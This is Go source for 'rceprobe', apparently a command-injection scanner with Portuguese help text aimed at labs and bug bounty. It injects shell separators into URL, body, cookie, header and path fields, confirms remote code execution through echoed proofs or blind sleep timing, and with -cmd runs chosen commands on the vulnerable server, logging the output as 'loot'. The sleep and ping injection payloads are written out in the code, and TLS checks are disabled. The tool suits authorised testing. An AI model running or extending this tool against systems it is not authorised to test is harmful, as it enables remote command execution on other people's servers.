package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/signal"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	toolName     = "rceprobe"
	agentePadrao = "rceprobe"
)

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type listaCSV []string

func (l *listaCSV) String() string { return strings.Join(*l, ", ") }
func (l *listaCSV) Set(v string) error {
	for _, x := range strings.Split(v, ",") {
		if x = strings.TrimSpace(x); x != "" {
			*l = append(*l, x)
		}
	}
	return nil
}

type opcoes struct {
	url      string
	metodo   string
	corpo    string
	cookie   string
	headers  listaFlag
	injs     listaCSV
	cmd      string
	tempo    bool
	segundos int
	threads  int
	rate     float64
	timeout  time.Duration
	listar   bool
	maxCorpo int64
}

func uso() {
	fmt.Fprint(os.Stderr, `rceprobe — prova injeção de comando (RCE)

Você diz ONDE testar; a ferramenta monta os separadores, manda e só reporta o
que tiver PROVA — o resultado de uma conta que só um shell faria. Para leitura
de arquivo (LFI / path traversal), use o lfiprobe.

USO
  rceprobe -u <url> -inj <ponto> [opções]

PONTOS DE INJEÇÃO (-inj, repetível; aceita vírgula)
  query:nome     parâmetro da URL          body:nome    campo do corpo (form ou JSON)
  cookie:nome    cookie                    header:Nome  cabeçalho
  path           o caminho da URL          auto         todos os detectados
  -listar        mostra os pontos que esta requisição tem, e sai

OPÇÕES
  -u   URL (com query, se houver)          -m   método (padrão: GET, ou POST com -d)
  -d   corpo                               -H   header "Chave: valor" (repetível)
  -b   cookie ("a=1; b=2")
  -cmd   comando a rodar DEPOIS de confirmar o RCE (só de leitura; ex.: id)
  -tempo  também testa RCE cego por tempo  -seg  segundos do sleep (padrão 5)
  -t   simultâneas (padrão 6)              -timeout  por requisição (padrão 12s)
  -rate  teto de requisições por segundo (0 = sem teto; aceita fração: 0.5)
  -json  NDJSON em stdout (ver ../EVENTOS.md)

RITMO
  -t limita quantas requisições estão VOANDO; -rate limita quantas SAEM por
  segundo. São perguntas diferentes: com -t 6 contra um alvo rápido saem ~300
  req/s. Em bug bounty, -rate é o que honra o "max N req/s" do escopo.
  429 e 503 freiam a varredura sozinhos, com Retry-After quando o alvo o manda.
  No -tempo o teto é ignorado entre as medições: um atraso artificial não pode
  concorrer com um atraso de fila, senão a medição deixa de significar algo.

EXEMPLOS
  # ver onde dá para injetar nesta requisição
  rceprobe -u "http://alvo.lab/ping.php?host=127.0.0.1" -listar

  # injeção de comando no parâmetro que cheira a comando
  rceprobe -u "http://alvo.lab/ping.php?host=127.0.0.1" -inj query:host -cmd id

  # campo JSON de uma API, a 2 req/s
  rceprobe -u http://alvo.lab/api/ping -d '{"host":"127.0.0.1"}' \
           -H "Content-Type: application/json" -inj body:host -rate 2

  # cego: sem eco na resposta, a prova é o atraso reproduzido duas vezes
  rceprobe -u "http://alvo.lab/v?f=1" -inj query:f -tempo -json
`)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.StringVar(&o.url, "u", "", "")
	fs.StringVar(&o.metodo, "m", "", "")
	fs.StringVar(&o.corpo, "d", "", "")
	fs.StringVar(&o.cookie, "b", "", "")
	fs.Var(&o.headers, "H", "")
	fs.Var(&o.injs, "inj", "")
	fs.StringVar(&o.cmd, "cmd", "", "")
	fs.BoolVar(&o.tempo, "tempo", false, "")
	fs.IntVar(&o.segundos, "seg", 5, "")
	fs.IntVar(&o.threads, "t", 6, "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 12*time.Second, "")
	fs.BoolVar(&o.listar, "listar", false, "")
	fs.BoolVar(&jsonOut, "json", false, "")
	fs.Int64Var(&o.maxCorpo, "maxcorpo", 512*1024, "")

	if err := fs.Parse(args); err != nil {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: %v\n", toolName, err)
		os.Exit(2)
	}
	if o.url == "" {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: falta -u\n", toolName)
		os.Exit(2)
	}
	if o.rate < 0 {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: -rate não pode ser negativo\n", toolName)
		os.Exit(2)
	}
	if o.threads < 1 {
		o.threads = 1
	}
	if o.segundos < 1 {
		o.segundos = 1
	}
	return o
}

func diga(format string, a ...any) {
	if jsonOut {
		return
	}
	fmt.Printf(format+"\n", a...)
}

type resultado struct {
	Ponto  ponto
	Pay    payload
	Ver    veredito
	Status int
	Ms     int64
}

func main() {
	o := parse(os.Args[1:])
	inicio := time.Now()
	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
	}
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339)})

	req, err := novoPedido(o.url, o.metodo, o.corpo, o.headers, o.cookie)
	if err != nil {
		die(inicio, err)
	}

	if o.listar {
		ps := req.Descobrir()
		diga("%s %s", req.Metodo, req.URL)
		if len(ps) == 0 {
			diga("nenhum ponto: a URL não tem query e o corpo está vazio")
		}
		for _, p := range ps {
			diga("  %-16s valor atual: %s", p.String(), cortar(p.Valor, 60))
			emit("ponto", evt{"tipo": p.Tipo, "nome": p.Nome, "valor": p.Valor})
		}
		fim(inicio, true, "", nil)
		return
	}

	pontos, err := req.Resolver(o.injs)
	if err != nil {
		die(inicio, err)
	}

	prova := novaProvaRCE()
	payloads := payloadsRCE(prova)

	cliente := &http.Client{
		Timeout:       o.timeout,
		Transport:     &http.Transport{Proxy: http.ProxyFromEnvironment, TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	ctx, cancelar := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancelar()

	lim := novoLimitador(o.rate)

	total := len(pontos) * len(payloads)
	fmt.Fprintf(os.Stderr, "%s: %d ponto(s) × %d payload(s) = %d requisição(ões)%s\n",
		toolName, len(pontos), len(payloads), total, tetoEmTexto(o.rate, total))
	for _, p := range pontos {
		fmt.Fprintf(os.Stderr, "  ponto: %s\n", p.String())
	}

	tipo := make(chan resultado, 16)
	var wg sync.WaitGroup
	vagas := make(chan struct{}, o.threads)
	var feitos int64
	var mu sync.Mutex

	go func() {
		for _, pt := range pontos {
			for _, pay := range payloads {
				if ctx.Err() != nil {
					break
				}
				wg.Add(1)
				vagas <- struct{}{}
				go func(pt ponto, pay payload) {
					defer wg.Done()
					defer func() { <-vagas }()
					r, ok := tentar(ctx, cliente, req, pt, pay, o.maxCorpo, lim)
					mu.Lock()
					feitos++
					n := feitos
					mu.Unlock()
					if n%25 == 0 {
						fmt.Fprintf(os.Stderr, "Progress: [%d/%d]\n", n, total)
					}
					if ok {
						tipo <- r
					}
				}(pt, pay)
			}
		}
		wg.Wait()
		close(tipo)
	}()

	confirmados := map[string]resultado{}
	for r := range tipo {
		chave := r.Ponto.String()
		if _, ja := confirmados[chave]; ja {
			continue
		}
		confirmados[chave] = r
		reportar(r, o)
		if o.cmd != "" && r.Pay.Molde != "" {
			rodarComando(ctx, cliente, req, r, prova, o, lim)
		}
	}

	if o.tempo && ctx.Err() == nil {
		for _, pt := range pontos {
			if _, ja := confirmados[pt.String()]; ja {
				continue
			}
			if r, ok := porTempo(ctx, cliente, req, pt, o); ok {
				confirmados[pt.String()] = r
				reportar(r, o)
			}
		}
	}

	freadas, intervalo := lim.resumo()
	if len(confirmados) == 0 {
		diga("nada confirmado: nenhum separador produziu prova de execução.")
		diga("Isso NÃO quer dizer que o parâmetro é seguro — quer dizer que estas variações não passaram.")
		if !o.tempo {
			diga("Sem eco na resposta o RCE não aparece aqui: -tempo mede o atraso de um sleep.")
		}
		if freadas > 0 {
			diga("Atenção: o alvo devolveu %d resposta(s) 429/503. Parte da varredura correu sob "+
				"rate limit, e resposta freada não vale como \"não vulnerável\".", freadas)
		}
	}
	extra := evt{}
	if freadas > 0 {
		extra["rate_limited"] = freadas
		extra["intervalo_final_ms"] = intervalo.Milliseconds()
	}
	fim(inicio, ctx.Err() == nil,
		map[bool]string{true: "", false: "interrompido por sinal"}[ctx.Err() == nil], extra)
}

func tetoEmTexto(rate float64, total int) string {
	if rate <= 0 {
		return ""
	}
	d := time.Duration(float64(total) / rate * float64(time.Second))
	return fmt.Sprintf(", a no máximo %g req/s (~%s)", rate, d.Round(time.Second))
}

func tentar(ctx context.Context, c *http.Client, p *pedido, pt ponto, pay payload, max int64, lim *limitador) (resultado, bool) {
	r, err := p.Montar(pt, pay.Valor)
	if err != nil {
		return resultado{}, false
	}
	if lim.esperar(ctx) != nil {
		return resultado{}, false
	}
	r = r.WithContext(ctx)
	t0 := time.Now()
	resp, err := c.Do(r)
	if err != nil {
		return resultado{}, false
	}
	defer resp.Body.Close()
	lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, max))
	ms := time.Since(t0).Milliseconds()

	if ver := avaliar(pay, string(b)); ver.Confirmado {
		return resultado{Ponto: pt, Pay: pay, Ver: ver, Status: resp.StatusCode, Ms: ms}, true
	}
	return resultado{}, false
}

func porTempo(ctx context.Context, c *http.Client, p *pedido, pt ponto, o opcoes) (resultado, bool) {
	base := medir(ctx, c, p, pt, "1", o.maxCorpo)
	if base < 0 {
		return resultado{}, false
	}
	esperado := time.Duration(o.segundos) * time.Second
	moldes := []struct{ nome, valor string }{
		{"sleep por ;", fmt.Sprintf(";sleep %d", o.segundos)},
		{"sleep por $()", fmt.Sprintf("$(sleep %d)", o.segundos)},
		{"sleep por crase", fmt.Sprintf("`sleep %d`", o.segundos)},
		{"ping do Windows", fmt.Sprintf("&ping -n %d 127.0.0.1", o.segundos+1)},
	}
	for _, m := range moldes {
		if ctx.Err() != nil {
			return resultado{}, false
		}
		d1 := medir(ctx, c, p, pt, m.valor, o.maxCorpo)
		if d1 < 0 || d1-base < esperado*8/10 {
			continue
		}
		d2 := medir(ctx, c, p, pt, m.valor, o.maxCorpo)
		if d2 < 0 || d2-base < esperado*8/10 {
			continue
		}
		return resultado{
			Ponto: pt,
			Pay: payload{Nome: "RCE cego por tempo (" + m.nome + ")", Valor: m.valor,
				Nota: "sem eco na resposta; a prova é o atraso reproduzido duas vezes"},
			Ver: veredito{Confirmado: true, Evidencia: fmt.Sprintf(
				"base %s, com sleep %s e %s (esperado ≥ %s)",
				base.Round(time.Millisecond), d1.Round(time.Millisecond),
				d2.Round(time.Millisecond), esperado)},
			Ms: d2.Milliseconds(),
		}, true
	}
	return resultado{}, false
}

func medir(ctx context.Context, c *http.Client, p *pedido, pt ponto, valor string, max int64) time.Duration {
	r, err := p.Montar(pt, valor)
	if err != nil {
		return -1
	}
	t0 := time.Now()
	resp, err := c.Do(r.WithContext(ctx))
	if err != nil {
		return -1
	}
	io.Copy(io.Discard, io.LimitReader(resp.Body, max))
	resp.Body.Close()
	return time.Since(t0)
}

func rodarComando(ctx context.Context, c *http.Client, p *pedido, r resultado, prova provaRCE, o opcoes, lim *limitador) {
	dentro, ini, fim := comandoDelimitado(prova, o.cmd)
	valor := fmt.Sprintf(r.Pay.Molde, dentro)
	req, err := p.Montar(r.Ponto, valor)
	if err != nil {
		fmt.Fprintf(os.Stderr, "%s: não consegui montar o -cmd: %v\n", toolName, err)
		return
	}
	if lim.esperar(ctx) != nil {
		return
	}
	resp, err := c.Do(req.WithContext(ctx))
	if err != nil {
		fmt.Fprintf(os.Stderr, "%s: o -cmd não respondeu: %v\n", toolName, err)
		return
	}
	defer resp.Body.Close()
	lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, o.maxCorpo))
	saida, ok := recortar(string(b), ini, fim)
	if !ok {
		diga("  -cmd    : %s — sem marcador na resposta; o comando pode não ter rodado", o.cmd)
		return
	}
	diga("  -cmd    : %s\n%s\n", o.cmd, indentar(saida))
	emit("loot", evt{
		"key":     "cmd:" + o.cmd,
		"url":     o.url,
		"bytes":   len(saida),
		"preview": cortar(saida, 2000),
	})
}

func reportar(r resultado, o opcoes) {
	diga("RCE CONFIRMADO em %s", r.Ponto.String())
	diga("  payload : %s", r.Pay.Valor)
	diga("  como    : %s", r.Pay.Nome)
	diga("  prova   : %s", cortar(r.Ver.Evidencia, 200))
	cmd := comandoDeRepro(o, r)
	diga("  repetir : %s\n", cmd)

	emit("finding", evt{
		"ftype": "rce-confirmada",
		"sev":   "crit",
		"title": "RCE em " + r.Ponto.String(),
		"detail": fmt.Sprintf("%s — payload %q; prova: %s", r.Pay.Nome, r.Pay.Valor,
			cortar(r.Ver.Evidencia, 300)),
		"url":  o.url,
		"cmds": []string{cmd},
	})
}

func comandoDeRepro(o opcoes, r resultado) string {
	var b strings.Builder
	b.WriteString(toolName + " -u " + citar(o.url))
	if o.metodo != "" {
		b.WriteString(" -m " + o.metodo)
	}
	if o.corpo != "" {
		b.WriteString(" -d " + citar(o.corpo))
	}
	for _, h := range o.headers {
		b.WriteString(" -H " + citar(h))
	}
	if o.cookie != "" {
		b.WriteString(" -b " + citar(o.cookie))
	}
	b.WriteString(" -inj " + citar(r.Ponto.String()))
	if o.rate > 0 {
		b.WriteString(fmt.Sprintf(" -rate %g", o.rate))
	}
	return b.String()
}

func citar(s string) string {
	if s == "" || strings.ContainsAny(s, " \t'\"|;&$`()<>*?[]{}") {
		return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
	}
	return s
}

func cortar(s string, n int) string {
	s = strings.TrimSpace(strings.ReplaceAll(s, "\n", " "))
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func indentar(s string) string {
	var b strings.Builder
	for _, l := range strings.Split(s, "\n") {
		b.WriteString("    " + l + "\n")
	}
	return strings.TrimRight(b.String(), "\n")
}

func die(inicio time.Time, err error) {
	fmt.Fprintf(os.Stderr, "%s: %v\n", toolName, err)
	fim(inicio, false, err.Error(), nil)
	os.Exit(1)
}

func fim(inicio time.Time, ok bool, errMsg string, extra evt) {
	e := evt{"ok": ok, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()}
	for k, v := range extra {
		e[k] = v
	}
	if errMsg != "" {
		e["err"] = errMsg
	}
	emit("end", e)
	if jsonW != nil {
		jsonW.Flush()
	}
}
